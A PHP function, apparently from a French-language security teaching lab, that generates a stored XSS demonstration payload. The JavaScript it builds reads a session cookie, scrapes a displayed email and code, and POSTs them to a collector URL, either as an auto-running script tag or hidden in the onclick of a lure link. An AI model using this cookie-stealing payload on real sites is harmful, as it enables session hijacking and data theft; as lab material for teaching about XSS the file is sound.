<?php
declare(strict_types=1);

// Le même exemple est adapté au nom de cookie de chacun des trois modes.
function demo_payload(string $mode, bool $automatic = false): string
{
    $cookie = MODES[$mode]['cookie'];
    $destination = collector_url() . '/collecte';
    $javascript = <<<JS
(() => {
  // Ce code s'exécute DANS le navigateur de la victime.
  const nomCookie = '$cookie';
  const cookie = document.cookie.split('; ')
    .find(element => element.startsWith(nomCookie + '='));
  const session = cookie ? cookie.slice(nomCookie.length + 1) : '';

  // Ces deux informations fictives sont déjà affichées dans la page.
  const email = document.querySelector('[data-demo-email]').textContent.trim();
  const code = document.querySelector('[data-demo-code]').textContent.trim();
  const resultat = document.querySelector('[data-xss-resultat]');
  resultat.textContent = 'Script exécuté · envoi en cours…';

  // Envoi uniquement au collecteur local. Aucun cookie n'est joint automatiquement.
  fetch('$destination', {
    method: 'POST',
    mode: 'no-cors',
    credentials: 'omit',
    body: new URLSearchParams({ mode: '$mode', session, email, code })
  }).then(() => {
    resultat.textContent = 'Script exécuté · requête envoyée au collecteur local.';
  }).catch(() => {
    resultat.textContent = 'Script exécuté, mais collecteur local inaccessible.';
  });
})();
JS;
    if ($automatic) return "<script>\n" . $javascript . "\n</script>";
    // Dans le scénario principal, le script stocké ne s'exécute qu'au clic sur ce lien.
    return 'Bonjour, voici le support du cours : ' . "\n"
        . '<a href="#document" onclick="' . e($javascript . ' return false;') . '">'
        . 'Consulter le document partagé</a>';
}
